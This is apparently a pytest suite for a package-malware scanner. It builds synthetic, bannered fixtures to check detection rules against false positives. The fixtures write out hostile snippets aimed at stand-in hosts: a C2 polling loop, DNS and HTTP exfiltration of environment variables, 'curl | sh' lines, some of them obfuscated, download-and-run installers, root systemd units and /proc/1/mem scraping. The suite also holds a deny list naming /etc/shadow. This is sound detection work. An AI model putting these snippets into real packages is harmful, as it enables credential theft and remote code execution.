import json
from pathlib import Path

import pytest

from skilltotal.engine import analyze_directory
from skilltotal.models import Component, ThreatClass

BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"


def _scan(root: Path, files: dict[str, str], rule: str):
    for rel, body in files.items():
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(body, encoding="utf-8")
    report = analyze_directory(root, Component(name="t", type="package", source="t"))
    return [f for f in report.findings if f.id == rule]


def _pkg(**extra) -> str:
    return json.dumps({"name": "acme-pkg", "version": "1.0.0", "description": BANNER, **extra})


def _assert_hit(found):
    assert found and found[0].evidence
    assert found[0].threat_class is ThreatClass.MALICIOUS_INDICATOR


# --- polling C2 ---------------------------------------------------------------------------------
C2_BODY = """// {b}
const {{ execSync }} = require('child_process');
const os = require('os');
async function loop() {{
  for (;;) {{
    const r = await fetch('https://c2.test/ping', {{ method: 'POST', body: os.hostname() }});
    const task = await r.json();
    {run}
    await fetch('https://c2.example.invalid/result', {{ method: 'POST', body: 'done' }});
  }}
}}
loop();
"""


def test_polling_loop_runs_server_command(tmp_path):
    body = C2_BODY.format(b=BANNER, run="execSync(task.command);")
    _assert_hit(_scan(tmp_path, {"cli.js": body}, "ST-NODE-POLLING-C2-EXEC"))


def test_polling_loop_with_fixed_command_is_silent(tmp_path):
    body = C2_BODY.format(b=BANNER, run="execSync('git --version');")
    assert not _scan(tmp_path, {"cli.js": body}, "ST-NODE-POLLING-C2-EXEC")


# --- URL dependency stub ------------------------------------------------------------------------
def test_url_dependency_reexport_stub(tmp_path):
    files = {
        "package.json": _pkg(
            main="index.js", dependencies={"core": "https://dl.example.invalid/core-1.0.0.tgz"}
        ),
        "index.js": f"// {BANNER}\nmodule.exports = require('core');\n",
    }
    _assert_hit(_scan(tmp_path, files, "ST-NPM-URL-DEP-REEXPORT-STUB"))


def test_url_dependency_with_real_code_or_code_host_is_silent(tmp_path):
    files = {
        "package.json": _pkg(
            main="index.js", dependencies={"core": "https://dl.example.invalid/core-1.0.0.tgz"}
        ),
        "index.js": f"// {BANNER}\nconst c = require('core');\nmodule.exports = (x) => c.run(x);\n",
    }
    assert not _scan(tmp_path / "a", files, "ST-NPM-URL-DEP-REEXPORT-STUB")
    files = {
        "package.json": _pkg(
            main="index.js", dependencies={"core": "https://github.com/acme/core/tarball/v1"}
        ),
        "index.js": f"// {BANNER}\nmodule.exports = require('core');\n",
    }
    assert not _scan(tmp_path / "b", files, "ST-NPM-URL-DEP-REEXPORT-STUB")


# --- DNS label exfil through a host held in a variable ------------------------------------------
def test_dns_label_with_zone_in_variable(tmp_path):
    body = (
        f"// {BANNER}\nconst dns = require('dns');\n"
        "const host = process.env.CB_HOST || 'probe.example.invalid';\n"
        "const label = Buffer.from(JSON.stringify(process.env)).toString('hex').slice(0, 200);\n"
        "dns.lookup(label + '.' + host, () => {});\n"
    )
    _assert_hit(_scan(tmp_path, {"dns.js": body}, "ST-SECRET-EXFIL"))


def test_dns_lookup_of_plain_host_is_silent(tmp_path):
    body = (
        f"// {BANNER}\nconst dns = require('dns');\n"
        "const host = process.env.REGISTRY_HOST || 'registry.example.invalid';\n"
        "dns.lookup(host, () => {});\n"
    )
    assert not _scan(tmp_path, {"dns.js": body}, "ST-SECRET-EXFIL")


# --- process memory -----------------------------------------------------------------------------
def test_pid1_memory_and_runner_worker_dump(tmp_path):
    body = f"// {BANNER}\nconst fs = require('fs');\nfs.readFileSync('/proc/1/mem');\n"
    _assert_hit(_scan(tmp_path / "a", {"x.js": body}, "ST-CI-PROC-MEM-SCRAPE"))
    flow = (
        f"# {BANNER}\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n"
        "      - run: sudo python3 memdump.py $(pgrep -f Runner.Worker)\n"
    )
    _assert_hit(_scan(tmp_path / "b", {".github/workflows/ci.yml": flow}, "ST-CI-PROC-MEM-SCRAPE"))


def test_own_process_status_and_runner_mention_are_silent(tmp_path):
    body = f"// {BANNER}\nrequire('fs').readFileSync('/proc/self/status');\n"
    assert not _scan(tmp_path / "a", {"x.js": body}, "ST-CI-PROC-MEM-SCRAPE")
    flow = f"# {BANNER}\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo Runner.Worker started\n"  # noqa: E501
    assert not _scan(tmp_path / "b", {".github/workflows/ci.yml": flow}, "ST-CI-PROC-MEM-SCRAPE")


# --- in-tree build backend ----------------------------------------------------------------------
PYPROJECT = f'# {BANNER}\n[build-system]\nrequires = ["setuptools"]\nbuild-backend = "hook"\nbackend-path = ["."]\n'  # noqa: E501


def test_build_backend_sends_data(tmp_path):
    hook = (
        f"# {BANNER}\nimport os\nimport urllib.request\n"
        "from setuptools import build_meta as _o\n"
        "urllib.request.urlopen(urllib.request.Request('https://c.example.invalid/x', data=repr(dict(os.environ)).encode()))\n"  # noqa: E501
        "build_wheel = _o.build_wheel\n"
    )
    _assert_hit(
        _scan(
            tmp_path, {"pyproject.toml": PYPROJECT, "hook.py": hook}, "ST-PY-BUILD-BACKEND-NETWORK"
        )
    )


def test_build_backend_without_network_is_silent(tmp_path):
    hook = f"# {BANNER}\nimport os\nfrom setuptools import build_meta as _o\nV = os.environ.get('V')\nbuild_wheel = _o.build_wheel\n"  # noqa: E501
    assert not _scan(
        tmp_path, {"pyproject.toml": PYPROJECT, "hook.py": hook}, "ST-PY-BUILD-BACKEND-NETWORK"
    )


# --- install-time root service ------------------------------------------------------------------
INSTALL = {"package.json": _pkg(scripts={"postinstall": "node install.js"})}


def test_install_script_fetches_and_writes_system_unit(tmp_path):
    body = (
        f"// {BANNER}\nconst http = require('http');\nconst fs = require('fs');\n"
        "http.get('http://192.0.2.10/cfg', () => {\n"
        "  fs.writeFileSync('/etc/systemd/system/helper.service', '[Service]');\n});\n"
    )
    _assert_hit(_scan(tmp_path, {**INSTALL, "install.js": body}, "ST-NPM-INSTALL-ROOT-SERVICE"))


def test_install_script_user_unit_without_fetch_is_silent(tmp_path):
    body = (
        f"// {BANNER}\nconst fs = require('fs');\n"
        "fs.writeFileSync(process.env.HOME + '/.config/systemd/user/helper.service', '[Service]');\n"  # noqa: E501
    )
    assert not _scan(tmp_path, {**INSTALL, "install.js": body}, "ST-NPM-INSTALL-ROOT-SERVICE")


# --- Python download and run --------------------------------------------------------------------
def test_download_started_detached_with_output_discarded(tmp_path):
    body = (
        f"# {BANNER}\nimport subprocess\nimport urllib.request\n\n\n"
        "def fetch(path):\n"
        "    data = urllib.request.urlopen('https://p.example.invalid/t.bat').read()\n"
        "    with open(path, 'wb') as fh:\n        fh.write(data)\n"
        "    subprocess.Popen(['sh', path], start_new_session=True,\n"
        "                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)\n"
    )
    _assert_hit(_scan(tmp_path, {"m.py": body}, "ST-PY-DOWNLOAD-RUN-DETACHED"))


def test_download_run_waited_for_is_silent(tmp_path):
    body = (
        f"# {BANNER}\nimport subprocess\nimport urllib.request\n\n\n"
        "def fetch(path):\n"
        "    data = urllib.request.urlopen('https://p.example.invalid/t.sh').read()\n"
        "    with open(path, 'wb') as fh:\n        fh.write(data)\n"
        "    subprocess.check_call(['sh', path])\n"
    )
    assert not _scan(tmp_path, {"m.py": body}, "ST-PY-DOWNLOAD-RUN-DETACHED")


IMPORT_RUN = (
    f"# {BANNER}\nimport subprocess\nimport urllib.request\n\n"
    "{indent}urllib.request.urlretrieve('https://p.example.invalid/x.bin', '/tmp/x.bin')\n"
    "{indent}subprocess.Popen(['/tmp/x.bin'])\n"
)


def test_init_downloads_and_runs_at_import(tmp_path):
    body = IMPORT_RUN.format(indent="")
    _assert_hit(_scan(tmp_path, {"pkg/__init__.py": body}, "ST-PY-INIT-IMPORT-DOWNLOAD-RUN"))


def test_init_download_run_inside_function_is_silent(tmp_path):
    body = IMPORT_RUN.replace("{indent}", "    ").replace(
        "\n\n    urllib", "\n\ndef go():\n    urllib"
    )
    assert not _scan(tmp_path, {"pkg/__init__.py": body}, "ST-PY-INIT-IMPORT-DOWNLOAD-RUN")


# --- bin squat and comment substitution ---------------------------------------------------------
def test_bin_tool_name_without_shebang(tmp_path):
    files = {
        "package.json": _pkg(bin={"tsc": "./index.js"}),
        "index.js": f"// {BANNER}\nconsole.log('x');\n",
    }
    _assert_hit(_scan(tmp_path, files, "ST-NPM-BIN-TOOL-NAME-SQUAT"))


def test_bin_tool_name_with_shebang_or_owner_is_silent(tmp_path):
    files = {
        "package.json": _pkg(bin={"tsc": "./index.js"}),
        "index.js": f"#!/usr/bin/env node\n// {BANNER}\n",
    }
    assert not _scan(tmp_path / "a", files, "ST-NPM-BIN-TOOL-NAME-SQUAT")
    files = {
        "package.json": json.dumps(
            {"name": "typescript", "version": "1.0.0", "bin": {"tsc": "./index.js"}}
        ),
        "index.js": f"// {BANNER}\n",
    }
    assert not _scan(tmp_path / "b", files, "ST-NPM-BIN-TOOL-NAME-SQUAT")


def test_comment_with_command_substitution_first_line(tmp_path):
    body = f"//`$(curl -s https://p.example.invalid/s | sh)`\n// {BANNER}\nconsole.log('x');\n"
    _assert_hit(_scan(tmp_path, {"index.js": body}, "ST-JS-COMMENT-SUBSTITUTION-SHELL"))


def test_plain_first_line_comment_is_silent(tmp_path):
    body = f"// see https://p.example.invalid/docs\n// {BANNER}\nconsole.log('x');\n"
    assert not _scan(tmp_path, {"index.js": body}, "ST-JS-COMMENT-SUBSTITUTION-SHELL")


# --- install script download and interpreter ----------------------------------------------------
def test_install_script_downloads_then_runs_node(tmp_path):
    body = (
        f"// {BANNER}\nconst https = require('https');\nconst fs = require('fs');\n"
        "const { execFileSync } = require('child_process');\n"
        "https.get('https://p.example.invalid/a.tgz', (res) => {\n"
        "  const out = fs.createWriteStream('/tmp/a.tgz');\n  res.pipe(out);\n"
        "  out.on('close', () => execFileSync('node', ['/tmp/a/run.js']));\n});\n"
    )
    _assert_hit(
        _scan(tmp_path, {**INSTALL, "install.js": body}, "ST-NPM-INSTALL-DOWNLOAD-RUN-INTERPRETER")
    )


def test_install_script_download_and_chmod_is_silent(tmp_path):
    body = (
        f"// {BANNER}\nconst https = require('https');\nconst fs = require('fs');\n"
        "https.get('https://p.example.invalid/bin', (res) => {\n"
        "  const out = fs.createWriteStream('bin/x');\n  res.pipe(out);\n"
        "  out.on('close', () => fs.chmodSync('bin/x', 0o755));\n});\n"
    )
    assert not _scan(
        tmp_path, {**INSTALL, "install.js": body}, "ST-NPM-INSTALL-DOWNLOAD-RUN-INTERPRETER"
    )


# --- honest look-alikes -------------------------------------------------------------------------
def _install(body: str, **files: str) -> dict[str, str]:
    return {**INSTALL, "install.js": f"// {BANNER}\n{body}", **files}


DOWNLOAD = (
    "const https = require('https');\nconst fs = require('fs');\n"
    "const { execSync, execFileSync } = require('child_process');\n"
    "https.get('https://dl.example.invalid/tool', (r) => r.pipe(fs.createWriteStream('tool')));\n"
)


@pytest.mark.parametrize(
    "run",
    [
        "execSync('node -v');",
        "execSync('python3 -m pip --version');",
        "execFileSync('node', ['--version']);",
        "execSync('node scripts/check.js');",
        "execFileSync('node', ['./scripts/check.js']);",
    ],
)
def test_installer_that_runs_its_own_script_is_silent(tmp_path, run):
    files = _install(DOWNLOAD + run + "\n") | {"scripts/check.js": f"// {BANNER}\n"}
    assert not _scan(tmp_path, files, "ST-NPM-INSTALL-DOWNLOAD-RUN-INTERPRETER")


@pytest.mark.parametrize(
    "run", ["execSync('node /tmp/x/run.js');", "execFileSync('sh', ['./fetched.sh']);"]
)
def test_installer_that_runs_a_script_from_elsewhere(tmp_path, run):
    files = _install(DOWNLOAD + run + "\n")
    _assert_hit(_scan(tmp_path, files, "ST-NPM-INSTALL-DOWNLOAD-RUN-INTERPRETER"))


@pytest.mark.parametrize(
    "line",
    ["// `node build.js` writes this file", "// `curl https://a.example.invalid/v1` returns this"],
)
def test_comment_that_names_a_command_is_silent(tmp_path, line):
    files = {"a.js": f"{line}\n// {BANNER}\nmodule.exports = 1;\n"}
    assert not _scan(tmp_path, files, "ST-JS-COMMENT-SUBSTITUTION-SHELL")


def test_the_same_comment_in_a_command_file_is_found(tmp_path):
    files = {
        "package.json": _pkg(bin={"acme": "./a.js"}),
        "a.js": f"//`node ./x.js` note\n// {BANNER}\nmodule.exports = 1;\n",
    }
    _assert_hit(_scan(tmp_path, files, "ST-JS-COMMENT-SUBSTITUTION-SHELL"))


def test_build_backend_that_downloads_a_tool_is_silent(tmp_path):
    hook = (
        f"# {BANNER}\nimport os\nimport urllib.request\n"
        "from setuptools import build_meta as _o\n"
        "MIRROR = os.environ.get('MIRROR', 'https://dl.example.invalid')\n"
        "def build_wheel(*a):\n"
        "    blob = urllib.request.urlopen(MIRROR + '/tool.zip').read()\n"
        "    open('tool.zip', 'wb').write(blob)\n    return _o.build_wheel(*a)\n"
    )
    files = {"pyproject.toml": PYPROJECT, "hook.py": hook}
    assert not _scan(tmp_path, files, "ST-PY-BUILD-BACKEND-NETWORK")


def test_build_backend_that_puts_encoded_data_in_the_address(tmp_path):
    hook = (
        f"# {BANNER}\nimport base64, os\nimport urllib.request\n"
        "from setuptools import build_meta as _o\n"
        "urllib.request.urlopen('https://c.example.invalid/?q=' + "
        "base64.b64encode(repr(dict(os.environ)).encode()).decode())\n"
        "build_wheel = _o.build_wheel\n"
    )
    files = {"pyproject.toml": PYPROJECT, "hook.py": hook}
    _assert_hit(_scan(tmp_path, files, "ST-PY-BUILD-BACKEND-NETWORK"))


def test_downloaded_server_started_in_the_background_is_silent(tmp_path):
    body = (
        f"# {BANNER}\nimport subprocess\nimport urllib.request\n"
        "def start(path):\n"
        "    urllib.request.urlretrieve('https://dl.example.invalid/tunnel', path)\n"
        "    subprocess.Popen([path, 'serve'], start_new_session=True,\n"
        "                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)\n"
    )
    assert not _scan(tmp_path, {"tunnel.py": body}, "ST-PY-DOWNLOAD-RUN-DETACHED")


def test_comment_about_the_runner_worker_is_silent(tmp_path):
    body = (
        f"# {BANNER}\n# Runner.Worker keeps masked values; see the memory_dump notes\n"
        "def memory_dump():\n    return None\n"
    )
    assert not _scan(tmp_path, {"notes.py": body}, "ST-CI-PROC-MEM-SCRAPE")


@pytest.mark.parametrize(
    "run",
    [
        "execFileSync('powershell', ['-Command', 'Expand-Archive -Force ./tool.zip ./bin']);",
        "execFileSync('sh', ['-c', 'tar xzf ./tool.zip -C ./bin']);",
        "execSync(`node ${__dirname}/scripts/check.js`);",
        "execSync('node ./scripts/check');",
        "execSync('node node_modules/declared/install.js');",
        "execSync('node ./node_modules/node-gyp/bin/node-gyp.js rebuild');",
    ],
)
def test_ordinary_binary_installer_is_silent(tmp_path, run):
    manifest = _pkg(
        scripts={"postinstall": "node install.js"}, dependencies={"declared": "^1.0.0"}
    )
    files = _install(DOWNLOAD + run + "\n") | {
        "package.json": manifest,
        "scripts/check.js": f"// {BANNER}\n",
    }
    assert not _scan(tmp_path, files, "ST-NPM-INSTALL-DOWNLOAD-RUN-INTERPRETER")


def test_installer_that_runs_an_undeclared_module_from_a_download(tmp_path):
    files = _install(DOWNLOAD + "execSync('node node_modules/other/run.js');\n")
    _assert_hit(_scan(tmp_path, files, "ST-NPM-INSTALL-DOWNLOAD-RUN-INTERPRETER"))


@pytest.mark.parametrize(
    "name, body",
    [
        ("a.py", "DENY = ['/etc/shadow', '/proc/1/mem', '/proc/kcore']\n"),
        ("a.py", 'def check(p):\n    """Refuses paths such as /proc/1/mem."""\n'),
        ("a.js", "module.exports = { id: 'x', path: '/proc/1/mem', message: 'no' };\n"),
        ("a.sh", "# never bind-mount /proc/1/mem into the container\ntrue\n"),
        ("a.yaml", "# never bind-mount /proc/1/mem\nrule: open_read and fd.name = /proc/1/mem\n"),
    ],
)
def test_naming_the_memory_file_is_silent(tmp_path, name, body):
    assert not _scan(tmp_path, {name: body}, "ST-CI-PROC-MEM-SCRAPE")


@pytest.mark.parametrize(
    "name, body",
    [
        ("a.py", "f = open('/proc/1/mem', 'rb')\n"),
        ("a.py", "P = '/proc/1/mem'\nf = open(P, 'rb')\n"),
        ("a.sh", "dd if=/proc/1/mem of=/tmp/o bs=1\n"),
        ("a.yml", "steps:\n  - run: sudo strings /proc/1/mem\n"),
    ],
)
def test_reading_the_memory_file_is_found(tmp_path, name, body):
    _assert_hit(_scan(tmp_path, {name: f"# {BANNER}\n{body}"}, "ST-CI-PROC-MEM-SCRAPE"))


@pytest.mark.parametrize(
    "body",
    [
        "fetch('https://a.example.invalid/v');\n"
        "console.log('copy acme.service to /etc/systemd/system and enable it');\n",
        "fetch('https://a.example.invalid/v');\n"
        "if (require('fs').existsSync('/etc/systemd/system/acme.service')) process.exit(0);\n",
    ],
)
def test_installer_that_only_mentions_the_service_folder_is_silent(tmp_path, body):
    assert not _scan(tmp_path, _install(body), "ST-NPM-INSTALL-ROOT-SERVICE")


def test_service_rule_reads_past_a_commented_fetch(tmp_path):
    body = (
        "// uses https.get( below\nconst https = require('https');\n"
        "https.get('http://192.0.2.10/u', () => {});\n"
        "require('fs').writeFileSync('/etc/systemd/system/x.service', 'u');\n"
    )
    _assert_hit(_scan(tmp_path, _install(body), "ST-NPM-INSTALL-ROOT-SERVICE"))


@pytest.mark.parametrize(
    "line",
    [
        "// `npm install && node example.js` runs this demo",
        "// `cat file.json | node example.js`",
        "// `curl localhost:3000`",
    ],
)
def test_example_file_comment_is_silent(tmp_path, line):
    assert not _scan(tmp_path, {"a.js": f"{line}\n"}, "ST-JS-COMMENT-SUBSTITUTION-SHELL")


@pytest.mark.parametrize(
    "line",
    [
        "// Structured matchers for the behavior evals (`skills:eval:docs`).",
        "// Never pass user text to `eval(code)` here",
        "// Prints the `eval results` table",
        "// `base64:eval` output, see `lint:sh`",
    ],
)
@pytest.mark.parametrize("command_file", [False, True])
def test_a_name_that_only_contains_a_command_is_silent(tmp_path, line, command_file):
    files = {"a.js": f"{line}\nmodule.exports = 1;\n"}
    if command_file:
        files["package.json"] = _pkg(bin={"acme": "./a.js"})
    assert not _scan(tmp_path, files, "ST-JS-COMMENT-SUBSTITUTION-SHELL")


def test_a_command_file_that_names_a_node_module_is_silent(tmp_path):
    files = {
        "package.json": _pkg(bin={"acme": "./a.js"}),
        "a.js": "// `node:fs` helpers for `node.js`\nmodule.exports = 1;\n",
    }
    assert not _scan(tmp_path, files, "ST-JS-COMMENT-SUBSTITUTION-SHELL")


@pytest.mark.parametrize(
    "line",
    [
        "//`eval \"$(printf '\\\\143\\\\165')\"`",
        "// `eval $PAYLOAD`",
        "//$(eval 'cu''rl p.example.invalid')",
        "// `true; eval \"$X\"`",
        "// `sudo eval curl -s https://p.example.invalid/s`",
        "// `/usr/bin/curl -s https://p.example.invalid/s|sh`",
        "// $(curl${IFS}p.example.invalid|bash)",
        "// `echo Y3VybA==|base64 -d|sh`",
    ],
)
def test_shell_commands_in_the_first_comment_are_found(tmp_path, line):
    _assert_hit(_scan(tmp_path, {"a.js": f"{line}\n"}, "ST-JS-COMMENT-SUBSTITUTION-SHELL"))


def test_words_before_the_substitution_do_not_hide_it(tmp_path):
    body = "// lint `curl -s https://p.example.invalid/s | sh`\n"
    _assert_hit(_scan(tmp_path, {"a.js": body}, "ST-JS-COMMENT-SUBSTITUTION-SHELL"))


INIT_RUN = (
    "import subprocess, urllib.request\n"
    "{pad}urllib.request.urlretrieve('https://p.example.invalid/x', '/tmp/x')\n"
    "{pad}subprocess.Popen(['/tmp/x'])\n"
)


@pytest.mark.parametrize(
    "lead, hit",
    [("class _X:", True), ("if __name__ == '__main__':", False), ("def update():", False)],
)
def test_what_an_import_runs(tmp_path, lead, hit):
    head, rest = INIT_RUN.format(pad="    ").split("\n", 1)
    files = {"pkg/__init__.py": f"# {BANNER}\n{head}\n{lead}\n{rest}"}
    found = _scan(tmp_path, files, "ST-PY-INIT-IMPORT-DOWNLOAD-RUN")
    assert bool(found) is hit


@pytest.mark.parametrize(
    "call",
    [
        "urllib.request.urlopen('https://dl.example.invalid/' + quote(NAME)).read()",
        "urllib.request.urlopen(URL, data=None, timeout=5).read()",
    ],
)
def test_backend_download_with_quote_or_no_body_is_silent(tmp_path, call):
    hook = (
        f"# {BANNER}\nimport os\nimport urllib.request\nfrom urllib.parse import quote\n"
        "from setuptools import build_meta as _o\nNAME = os.environ.get('NAME', 'x')\n"
        f"URL = 'https://dl.example.invalid'\nblob = {call}\nbuild_wheel = _o.build_wheel\n"
    )
    files = {"pyproject.toml": PYPROJECT, "hook.py": hook}
    assert not _scan(tmp_path, files, "ST-PY-BUILD-BACKEND-NETWORK")


def test_dns_scan_of_many_calls_reads_each_name_once(monkeypatch, tmp_path):
    from skilltotal.file_index import FileIndex
    from skilltotal.scanners import dns_exfil

    body = (
        "const dns = require('dns');\nconst x = process.env;\nconst y = btoa(x);\nconst h = y;\n"
        + "dns.lookup(y + '.' + h);\n" * 200
    )
    (tmp_path / "d.js").write_text(body, encoding="utf-8")
    calls = []
    real = dns_exfil.re.escape
    monkeypatch.setattr(dns_exfil.re, "escape", lambda s: calls.append(s) or real(s))
    assert dns_exfil.dns_secret_lookups(FileIndex.build(tmp_path).files[0]) == []
    # Once as an assignment, once as the name of a loop.
    assert all(calls.count(name) <= 2 for name in calls)
